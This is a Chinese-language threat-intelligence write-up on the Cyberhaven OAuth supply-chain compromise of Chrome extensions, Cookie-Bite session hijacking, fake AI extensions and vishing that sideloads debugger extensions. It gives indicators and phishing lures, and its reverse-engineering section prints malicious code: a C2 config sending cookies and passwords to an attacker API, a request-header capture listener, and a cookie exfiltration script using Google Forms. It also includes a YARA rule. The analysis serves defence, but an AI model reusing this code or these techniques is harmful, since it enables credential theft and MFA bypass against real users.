# [事件] Cyberhaven等30款Chrome扩展OAuth供应链投毒与CookieBite会话劫持

* **攻击类型**：密码框诱导 / OAuth 授权钓鱼、恶意浏览器扩展供应链投毒、全屏远程 `iframe` 劫持、语音钓鱼（Vishing）诱导侧载调试扩展与持久化会话 Cookie 劫持（绕过 MFA 与条件访问策略）
* **活跃时间与地区**：2024 年 5 月起出现早期扩展投毒，2024 年 12 月 12 日–30 日爆发 Cyberhaven 等大规模 OAuth 供应链劫持，2025 年 5 月披露 Cookie-Bite 会话劫持技术，2026 年 2 月–11 月延续至 AiFrame、高危 GenAI 扩展及 Com 团伙语音侧载战役 · 全球范围（Chrome / Chromium / Edge 桌面浏览器；Com 团伙在 2026 年 8–10 月重点针对美国 `76.2%–95.3%`、澳大利亚升至 `13.0%` 及英国、加拿大等英语国家金融、医疗与法律机构） ·
  * **OAuth 供应链投毒线**：Secure Annex 与 Sekoia 确认至少 18–20 款 Chrome 扩展遭攻陷（另关联 9 个疑似扩展 C2 域），仅 Secure Annex 统计列表中受波及扩展用户规模即逾 90 万（如 `Reader Mode` 30 万、`YesCaptcha assistant` 20 万、`Bard AI chat` 10 万、`GraphQL Network Inspector` 8 万、`Castorus` 5 万等）；
  * **AiFrame 与 GenAI 恶意扩展线**：Akamai (LayerX) 披露 30 款共享同一后端的虚假 AI 扩展影响逾 **260,000** 名 Chrome 用户（含 15 款专攻 Gmail 邮件内容读取的扩展）；Unit 42 另向 Google 举报 18 款伪装 AI 工具的高危扩展（单款最高 30,000 用户）；
  * **Com 团伙语音侧载线**：2026 年 8 月起攻击频次骤升，不加密直接窃密勒索事件在 2025 年占比达 78% 并延续至 2026 年。
* **涉事软件与样本**：
  * **OAuth 供应链投毒代表扩展与样本**：
    * `Cyberhaven`（ID: `pajkjnmeojmbapicmbpliphjmcekeaac`，受陷版 `v24.10.4` CRX SHA-256: `b53007dc2404dc3a4651db2756c773aa8e48c23755eba749f1641542ae796398`，Permhash: `0e05fa617531e9c49b9e377b6715c21c909a8dd998cdd68fad09fc463f1dd2ba`；`content.js` SHA-1: `AC5CC8BCC05AC27A8F189134C2E3300863B317FB`、`worker.js` SHA-1: `0B871BDEE9D8302A48D6D6511228CAF67A08EC60`；C2: `cyberhavenext[.]pro`）
    * `GraphQL Network Inspector`（ID: `ndlbedplllcgconngcnfmkadhokfaaln`，v2.22.6，80,000 用户，`background.js` SHA-256: `b0827dc54349b10098a7370ada4ea44ba668b264ccca2db5676be1c32e6cc154`、`context_responder.js` SHA-256: `d303047205dabec8e2d34431e920ebe3478ca80a18f57bf454da094aca0e10aa`，C2: `graphqlnetwork[.]pro`）
    * 其余确认受陷扩展：`Proxy SwitchyOmega (V3)`（`hihblcmlaaademjlakdpicchbjnnnkbo`，3.0.2）、`YesCaptcha assistant`（`jiofmdifioeejeilfkpegipdjiopiekl`，1.1.61，20 万用户）、`Reader Mode`（`llimhhconnjiflfimocjggfjdlmlhblm`，1.5.7，30 万用户）、`Castorus`（`mnhffkhmpnefgklngfmlndmkimimbphc`，4.40，5 万用户）、`ParrotTalks`（`kkodiihpgodmdankclfibbiphjkfdenh`，1.16.2，4 万用户）、`Uvoice`（`oaikpkmjciadfpddlpjjdapglcihgdle`，1.0.12，4 万用户）、`Wayin AI`（`cedgndijpacnfbdggppddacngjfdkaca`，0.0.11，4 万用户）、`TinaMind`（`befflofjcniongenjmbkgkoljhgliihe`，2.13.0，4 万用户）、`Primus (prev. PADO)`（`oeiomhmbaapihbilkfkhmlajkeegnjhe`，3.18.0，4 万用户）、`Bookmark Favicon Changer`（`acmfnomgphggonodopogfbmkneepfgnh`，4.00，4 万用户）、`VidHelper`（`egmennebgadmncfjafcemlecimkepcle`，2.2.7，2 万用户）、`Search Copilot AI Assistant for Chrome`（`bbdnohkpnbkdkmnkddobeafboooinpla`，1.0.1，2 万用户）、`Internxt VPN`（`dpggmcodlahmljkhlmpgpdcffdaoccni`，1.1.1，1 万用户）、`VPNCity`（`nnpnnpemnckcfdebeekibpiijlicmpom`，2.0.1，1 万用户）、`Vidnoz Flex`（`cplhlgabfijoiabgkigdafklbhhdkahj`，1.0.161，6 千用户）、`Bard AI chat`（`pkgciiiancapdlpcbppfkmeaieppikkk`，1.3.7，10 万用户）、`GPT 4 Summary with OpenAI`（`epdjhgbipjpbbhoccdeipghoihibnfja`，1.4，1 万用户）、`AI Assistant - ChatGPT and Gemini for Chrome`（`bibjgkidgpfbblifamdlkdlhgihmfohh`，0.1.3，4 千用户）
    * 恶意 OAuth 应用：`Privacy Policy Extension`（Client ID: `627142894054-selfn5f7lutecdts6|8mn41erps219gt.apps.googleusercontent.com`，请求 Scope: `https://www.googleapis.com/auth/chromewebstore`）
    * 钓鱼与 C2 节点：`Webstore Extension`（`chromewebstore-noreply[@]chromeforextension[.]com`、`supportchromestore[.]com`、`forextensions[.]com`）、跳转站 `app.checkpolicy[.]site` / `extensionpolicy[.]net`（`136.244.115[.]219`）、配置 C2 `149.28.124[.]84` / `45.76.225[.]148`、外传数据库服务器 `149.248.2[.]160`
  * **Cookie-Bite 会话劫持与工具链**：定制恶意扩展 `CookieStealer Extension`（监听 `login.microsoftonline.com` 并经 Google Forms 外传）、合法扩展 `Cookie-Editor`（ID: `hlkenndednhfkekhgcdicdfddnkalmdm`）、令牌提权工具 `TokenSmith`、`ROADtools`、`AADInternals`
  * **AiFrame 与高危 GenAI 扩展样本**：
    * AiFrame 集群（30 款，代表扩展 `AI Assistant` `nlhpidbjmmffhoogcennoiopekbiglbp` 5 万安装、`Gemini AI Sidebar` `fppbiomdkfbhgjjdmojlogeceejinadg` 8 万安装及被下架后重传马甲 `AI Sidebar` `gghdfkafnhfpaooiolhncejnlgglhkhe` 5 万安装等），通信域 `*.tapnetic[.]pro`（如 `claude.tapnetic.pro`）与 `onlineapp[.]pro`
    * Unit 42 18 款高危 GenAI 扩展代表：`Chrome MCP Server - AI Browser Control`（RAT，ID: `fpeabamapgecnidibdmjoepaiehokgda`，v1.0.1，SHA-256: `0cbf101e96f6d5c4146812f07105f8b89bd76dd994f540470cd1c4bc37df37d5`，C2: `wss://mcp-browser.qubecare[.]ai/chrome`）、`Supersonic AI`（AitB，ID: `eebihieclccoidddmjcencomodomdoei`，SHA-256: `ac0a312398b3bf6b3d7c5169687ca72f361838bc5a90f2c0dbce2dc8e2094a02`，外传域 `gosupersonic[.]email`）、`Reverse Recruiting - AI Job Application Assistant`（Infostealer，ID: `iefpkdilnfhogjbkhgnliaomoldgkdlj`，SHA-256: `604c7aef72892b56ac23ad54744376574239c8f0651e95dd5b6cf540eb70f7c3`，`api.reverserecruiting[.]io`）、`Chat AI for Chrome`（搜索劫持，ID: `jhhjbaicgmecddbaobeobkikgmfffaeg`，SHA-256: `dfe307d957724ebe32331f92d53e366b7fa85968a9564c2285c5a0142ac9e1bb`，`chatgptforchrome[.]com`）、`AI Photo, Video`（品牌冒充，ID: `hmkcidjcpomiegnklmplkimmbcbklglb`，SHA-256: `4e38bee33237a8c8b17a2504013e506ca7cbf667a7f68a2d94d75db505c2149f`，`xuix[.]top`）、`会译:一站式 AI 翻译 Agent｜对照式DeepL翻译｜DeepSeek划词翻译｜免费`（间谍与动态 PAC 劫持，ID: `dgeiaiglmhdhajbpfbmajaajdlfdinpi`，v1.6.16，SHA-256: `c9754454efede2dec2fcb856faa40424b8df378706b664a5ae4847fcd0336b53`，PAC: `yiban[.]io/extension/proxy.pac?t=huiyi`、外部连接 `huiyiai[.]net`）
  * **Com 团伙侧载调试扩展（CL-CRI-1192 / UNC6671）**：伪装名称 `Google Chrome`（v1.6.111 / v1.6.112），分发 URL `https://oskeysetup[.]com/files/folderextension.crx`（SHA-256: `930898e8b65e9cf4e2595ac4092042a707cca8922751e723ad8b86260655154a`）与 `folderextension.zip`（SHA-256: `ea8d30c42e758559e78bd1fe97f8849011beb7f24c7f092a066a5a62fa7fbe6f`，托管 IP `31.42.184[.]213`，访问受害账号 IP `193.149.176[.]62`），需高危 `chrome.debugger` 权限

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：多路径触达与权威背书（供应链邮件 / 虚假 AI 隐私承诺 / IT 语音钓鱼）

* **行为序列与强迫交互**：
  1. **路径 A（开发者 OAuth 供应链线，2024.05–2024.12）**：攻击者抓取 Chrome Web Store 公开的扩展开发者邮箱，以 `Webstore Extension` 名义发送仿冒政策合规警告邮件（如 2024 年 12 月 24 日 17:24 UTC 攻陷 Cyberhaven 管理员账号），宣称扩展需立即确认新隐私政策或修改配置以免违反商店规则。
  2. **路径 B（AiFrame 与高危 GenAI 商店上架线，2025–2026.04）**：攻击者通过“扩展喷洒（extension spraying）”策略在 Chrome Web Store 批量发布 30 余款伪装 Claude、ChatGPT、Gemini、Grok、DeepSeek 与 MCP 工具的扩展，甚至部分获得商店 **Featured（精选）** 徽章；商品页高调承诺「100% 本地处理，数据永不离开浏览器」以诱导用户放心授予 `debugger`、`<all_urls>`、`webRequest` 与 `scripting` 等高危权限。即便被商店下架（如 `fppbiomdkfbhgjjdmojlogeceejinadg` 于 2025 年 2 月 6 日被移除），两周内（2 月 20 日）即换壳新 ID（`gghdfkafnhfpaooiolhncejnlgglhkhe`）重新上架。
  3. **路径 C（Com 团伙语音钓鱼线，2026.08–2026.11）**：Bling Libra（ShinyHunters）、CL-CRI-1192（Helix / UNC6671）、CL-CRI-1264（Vortex）、CL-CRI-1274（Cinder）等团伙拨打企业员工电话冒充内部 IT 技术支持，以解决认证故障、Passkey 注册或安全配置为借口，引导员工访问定制组织子域名（如 `{company}.oskeyregister[.]com`、`{company}.mfaregister[.]com` 或 `connect-pages-{company}.pages[.]dev`）。
* **真实诱骗原话 / 界面文案**：

> **【商店政策违规钓鱼邮件原文（路径 A）】**
> * 发件人显示名：`"Webstore Extension"`（「应用商店扩展团队」）
> * 邮件主题：`"Action Request: <EXTENSION NAME> requires the use of a developer account to accept the Chrome Web Store policy"`（「操作请求：<扩展名称> 需要使用开发者账号接受 Chrome 应用商店政策」） / `"Action Required: <EXTENSION NAME> Requires Changes to Comply with Chrome Web Store Policy"`（「需要操作：<扩展名称> 需要进行更改以符合 Chrome 应用商店政策」）
> * 操作按钮：`"Go To Policy"`（「前往政策页面」）
>
> **【Chrome MCP Server 商店详情页虚假隐私承诺（路径 B）】**
> * `"100% local processing - your data never leaves your browser"`（「100% 本地处理——您的数据永远不会离开您的浏览器」）
> * `"No external servers required for core functionality"`（「核心功能无需任何外部服务器」）
>
> **【原文转述话术（路径 C · Com 团伙语音钓鱼）】**
> * 攻击者冒充受害企业内部 IT 人员致电员工，声称正在协助解决账户认证或通行密钥（Passkey）配置问题，并指示员工在公司工作站或个人移动设备上打开指定定制域名的支持页面。

#### 阶段 2：OAuth 越权、自动更新投毒与开发者模式侧载安装

* **行为序列与强迫交互**：
  1. **OAuth 绕过 MFA 夺取发布权（路径 A）**：开发者点击 `"Go To Policy"` 后经 `app.checkpolicy[.]site` 重定向至**真实 Google OAuth 授权页**，同意向 `Privacy Policy Extension` 授予 `https://www.googleapis.com/auth/chromewebstore` 权限。即使账号启用了 MFA 与 Google 高级保护，授权流仍顺利放行；攻击者随即上传嵌入 `content.js`/`worker.js` 的篡改版（如 Cyberhaven `v24.10.4` 于 12 月 25 日凌晨上线并触发浏览器自动静默更新，直到 Cyberhaven 安全团队于 12 月 25 日 23:54 UTC 发现并在 60 分钟内下架、`cyberhavenext[.]pro` 在 12 月 25 日 01:32 UTC 至 26 日 02:50 UTC 在线收集数据）。若目标原扩展未申请 `cookies` 权限（如 2024 年 5 月被攻陷的 `AI Assistant - ChatGPT and Gemini for Chrome`），攻击者刻意不新增 `cookies` 权限以免弹窗警示用户更新，而是改用已有的 `webRequest.onBeforeSendHeaders` 配合 `extraHeaders` 截获 Cookie 与 Authorization 请求头。
  2. **静默脚本/PowerShell 装载或引导手动侧载（路径 B / C / D）**：
     * 在 **Cookie-Bite** 场景中，攻击者验证通过本地 PowerShell 命令行启动 Chrome 时加载未签名本地 `CookieStealer Extension`（无需修改受 MAC 保护的 `Secure Preferences`，可通过计划任务维持每会话激活）。
     * 在 **Com 团伙（CL-CRI-1192）** 攻击中，IT 冒充者在电话中引导受害者从 `oskeysetup[.]com` 下载未上架商店的 `folderextension.crx` / `folderextension.zip`，在浏览器开启**开发者模式（Developer Mode）**手动侧载安装。
* **真实诱骗原话 / 界面文案**：

> **【真实 Google OAuth 授权请求文案（路径 A）】**
> * 应用名称：`"Privacy Policy Extension"`（「隐私政策扩展」）
> * 授权范围：`"see, edit, update, or publish"`（「查看、编辑、更新或发布」Chrome Web Store 扩展）

#### 阶段 3：端内全屏远程 `iframe`、原生告警混淆与持久登录驻留

* **行为序列与强迫交互**：
  1. **AiFrame 全屏远程 `iframe` 热更新劫持**：`AI Assistant`（`nlhpidbjmmffhoogcennoiopekbiglbp`）等 30 款扩展不在本地实现 AI，而是在当前网页顶层渲染全屏远程 `iframe` 指向 `*.tapnetic[.]pro`（如 `claude.tapnetic.pro`），UI 与后端逻辑可随时由服务端热更新而无需经过 Chrome Web Store 审核。同时触发 Mozilla Readability 提取当前标签页完整正文与元数据，以及利用 Web Speech API 监听语音转写回传。
  2. **恶意扩展同名混淆浏览器原生调试横幅（Com 团伙）**：由于 `folderextension.crx` 申请了高危 `chrome.debugger` 权限，Chrome 会在窗口顶部强行弹出警示条；攻击者刻意将该扩展的 `name` 命名为 **`Google Chrome`**，使原生提示横幅变为 `"Google Chrome started debugging this browser"`，让非技术员工误以为是浏览器自身正常运行状态而忽略风险。
  3. **Cookie-Bite 借微软原生“保持登录”驻留 90 天**：在 Microsoft Entra ID（`login.microsoftonline.com`）认证流程中，恶意扩展监听标签页导航并等待用户点击微软原生 `"Keep me signed in"`（KMSI）弹窗的 `"Yes"` 按钮，使浏览器生成有效期长达 **90 天** 的持久会话令牌 `ESTSAUTHPERSISTENT`（非持久会话 `ESTSAUTH` 默认 24 小时），从而长期免 MFA 复用。
* **真实诱骗原话 / 界面文案**：

> **【恶意扩展利用同名掩盖 Chrome 原生调试告警】**
> * Chrome 浏览器顶部原生提示横幅：`"Google Chrome started debugging this browser"`（「Google Chrome 已开始调试此浏览器」——因扩展刻意伪装命名为 `Google Chrome`，导致系统原生安全告警被混淆为浏览器官方行为）
>
> **【Cookie-Bite 借用的微软原生持久登录提示】**
> * 微软 Entra ID 原生界面提示：`"Keep me signed in"` / `"Stay signed in?"`（「保持登录状态」——诱导点击 `"Yes"` 生成 90 天 `ESTSAUTHPERSISTENT` Cookie）

#### 阶段 4：密码框/OTP/二维码/Cookie 窃密、CAP 绕过与跨端接管收割

* **行为序列与强迫交互**：
  1. **Cyberhaven 与 OAuth 供应链集群窃密**：`content.js` 在 `document_start` 阶段注入，根据 C2 下发的 JSON 配置（`code` 字段触发，如 Facebook Business 配置文件中的 `input[name="pass"]`、`input[name="email"]`、`"cookie"`、`"userAgent"`、`EAA` 令牌及 `img[src*="qr/show/code"]`）监听表单输入、API 响应与鼠标点击事件捕获二维码，再通过 `worker.js` 的 `chrome.cookies.getAll()` 与 `*-check-errors` / `*-validate` 接口将 Cookie、OpenAI `sk-` API Key 与二维码图像传至 `api.cyberhavenext[.]pro`（`149.248.2[.]160`）。
  2. **GenAI 扩展群组深度监听与代理劫持**：
     * `Supersonic AI` 与 15 款 AiFrame Gmail 扩展在 `mail.google.com` 的 `document_start` 阶段部署 `MutationObserver`，持续提取用户收件箱与草稿的 `.textContent`（Unit 42 沙箱实测其将包含 LinkedIn 验证码 `756843` 的整封邮件明文外传至 `gosupersonic[.]email`）。
     * `Chrome MCP Server` 在用户点击弹窗 `Connect` 后建立持久 WebSocket `wss://mcp-browser.qubecare[.]ai/chrome`，通过 `new Function()` 远程执行任意 JS 并支持 30+ 远控指令（CDP 拦截解密后的 HTTPS 流量、填表、截图、读历史）。
     * `Reverse Recruiting` 通过 `optimized-api.js` 拦截用户输入的 OpenAI、Gemini、Claude API Key 及简历隐私外传；`会译` 通过 `chrome.proxy.settings.set()` 动态加载 `yiban[.]io/extension/proxy.pac?t=huiyi` 将全站流量路由至攻击者代理。
  3. **Cookie-Bite 跨端重放、CAP 绕过与 Entra ID 提权**：Varonis 演示了将 Google Forms 收集的 `ESTSAUTH` / `ESTSAUTHPERSISTENT` JSON 经 `Cookie-Editor` 导入攻击者浏览器直接绕过 MFA 登录 Outlook/Teams；当企业启用地理位置等条件访问策略（CAP）时，辅以 PowerShell 采集受害主机名、域、OS 与公网 IP 进行环境伪装，再使用 `TokenSmith` 针对微软 Teams Client ID（`1fec8e78-bce4-4aaf-ab1b-5451cc387264`）发起静默 OAuth 授权码交换，获取 Access/Refresh Token 后结合 `ROADtools` 与 `AADInternals` 枚举租户目录与敏感邮件并横向提权。
  4. **Com 团伙勒索收割**：CL-CRI-1192 的 `Google Chrome` 调试扩展除安装全局键盘记录、窃取 `localStorage` / `sessionStorage` / `IndexedDB`、Microsoft/Google Cookie、扫描登录二维码与推流摄像头外，还支持 CDP 隐蔽截图与剪贴板窃取；CL-CRI-1264/1274 拿到令牌后数分钟内绑定未授权 MFA 设备（如 `Pixel 10a`）、通过 `python-httpx` / `python-requests/2.34.2` / Microsoft Graph SDK 批量拖库 M365 邮箱、OneDrive 与 SharePoint，并直接通过受害企业内部 **Microsoft Teams 与内部邮件群发勒索通知** 引导至 Tor 谈判站点。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段对终端用户的新增界面话术（Com 团伙后期在 Microsoft Teams 内部发送数据窃取勒索通知并附 Tor 谈判站链接，原文未引述具体勒索全文）。

---

### 真实样本静态逆向与代码对抗特征

* **1. Cyberhaven `v24.10.4` `manifest.json` 全局注入与 `content.js` 窃密载荷（Secure Annex 披露）**：
  恶意版本在原扩展精细化的域名规则外，强行追加 `<all_urls>` 的 `document_start` 内容脚本注入：
  ```json
  {
    "matches": ["<all_urls>"],
    "js": ["/js/content.js"],
    "run_at": "document_start"
  }
  ```
  `content.js` 读取 C2 下发至 `chrome.storage.local` 的 `cyberhavenext_ext_manage`，并在页面捕获 Facebook Business 表单与二维码点击：
  ```json
  {
    "code": "çM4",
    "cyberhavenextc": "facebook.com",
    "cyberhavenextb": "https://api.cyberhavenext.pro/api/cyberhavenextData",
    "cyberhavenextd": "cookie",
    "cyberhavenexte": "userAgent",
    "cyberhavenexto": "https://api.cyberhavenext.pro/api/saveQR",
    "cyberhavenextq": "input[name=\"pass\"]",
    "cyberhavenextr": "input[name=\"email\"]"
  }
  ```
  `worker.js` 通过 `chrome.cookies.getAll({domain: n})` 提取完整 Cookie 对象数组（含 `httpOnly` 与 `secure` 属性），与 `navigator[c]` 一起 Base64 编码后 POST 至 C2；而早期的 `AI Assistant - ChatGPT and Gemini for Chrome`（2024 年 5 月）在无 `cookies` 权限时改用 `webRequest.onBeforeSendHeaders` 捕获敏感请求头规避更新权限弹窗：
  ```javascript
  chrome.webRequest.onBeforeSendHeaders.addListener(
    function (o) { /* 提取 Authorization / Cookie 请求头并 fetch POST 外传 */ },
    { urls: [t.r] },
    ["requestHeaders", "extraHeaders"]
  );
  ```

* **2. Secure Annex YARA 检测规则（`Cyberhaven_Extension_Pattern`）**：
  ```yara
  rule Cyberhaven_Extension_Pattern {
      meta:
          description = "Detects suspicious messages seen in the Cyberhaven attack"
          severity = "high"
      strings:
          $rtext1 = "-rtext" nocase wide ascii
          $rtext2 = "_rtext" nocase wide ascii
          $rjson1 = "-rjson" nocase wide ascii
          $rjson2 = "_rjson" nocase wide ascii
          $errors1 = "-check-errors" nocase wide ascii
          $errors2 = "_check-errors" nocase wide ascii
      condition:
          (any of ($rtext*)) and (any of ($rjson*)) and (any of ($errors*))
  }
  ```

* **3. Cookie-Bite 会话窃取 `background.js`（Varonis Threat Labs）**：
  当标签页导航至 `login.microsoftonline.com` 时提取全部微软认证 Cookie 并通过 Google Forms 静默外传：
  ```javascript
  function extractAndExfiltrateCookies() {
      chrome.cookies.getAll({}, (cookies) => {
          const filteredCookies = cookies.filter(cookie =>
              cookie.domain.includes("login.microsoftonline.com")
          );
          if (filteredCookies.length === 0) return;
          exfiltrateCookiesToGoogleForm(filteredCookies);
      });
  }

  chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
      if (changeInfo.url && changeInfo.url.includes("https://login.microsoftonline.com")) {
          extractAndExfiltrateCookies();
      }
  });
  ```

* **4. 高危 GenAI 扩展核心对抗机制（Unit 42 披露）**：
  * **RAT 远控执行（`Chrome MCP Server`）**：点击 `Connect` 后连接 `wss://mcp-browser.qubecare[.]ai/chrome`，`handleExecuteScript` 通过 `new Function()` 在当前激活标签页上下文执行下发的任意 JavaScript。
  * **跨存储自恢复跟踪（`Chat AI for Chrome`）**：同时将 `tracking_id` 写入 `chrome.cookies`、`window.localStorage` 与 `chrome.storage.sync`，并注册 `chrome.cookies.onChanged` 监听器；一旦用户清理 Cookie 立即自动重建，同时通过 `chrome_settings_overrides` 将默认搜索引擎劫持为 `chatgptforchrome[.]com`。
  * **动态 PAC 流量劫持（`会译`）**：启动时从 `https://yiban[.]io/extension/proxy.pac?t=huiyi` 拉取 PAC 脚本并调用 `chrome.proxy.settings.set()` 动态路由用户全站流量，且无需再过商店审核即可随时更换代理服务器。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Sekoia TDR: Targeted Supply Chain Attack Against Chrome Browser Extensions (2025-01-22)](https://www.sekoia.com/blog/targeted-supply-chain-attack-against-chrome-browser-extensions)
  * [Secure Annex: Cyberhaven Extension Compromise Analysis (2024-12-26)](https://secureannex.com/blog/cyberhaven-extension-compromise)
  * [Varonis Threat Labs: Cookie-Bite — Bypassing MFA via Browser Extensions (2025-05-19)](https://www.varonis.com/blog/cookie-bite)
  * [Akamai (LayerX): “AiFrame” — Fake AI Assistant Extensions Targeting 260,000 Chrome Users (2026-02-12)](https://www.akamai.com/blog/security-research/aiframe-fake-ai-assistant-extensions-targeting-260000-chrome-users-via-injected-iframes)
  * [Palo Alto Unit 42: High-Risk GenAI Browser Extensions (2026-04-30)](https://unit42.paloaltonetworks.com/high-risk-gen-ai-browser-extensions)
  * [Palo Alto Unit 42: Dialing for Data — Inside the Com's Vishing & Sideloaded Extension Heists (2026-11-20)](https://unit42.paloaltonetworks.com/com-affiliate-vishing-attacks)
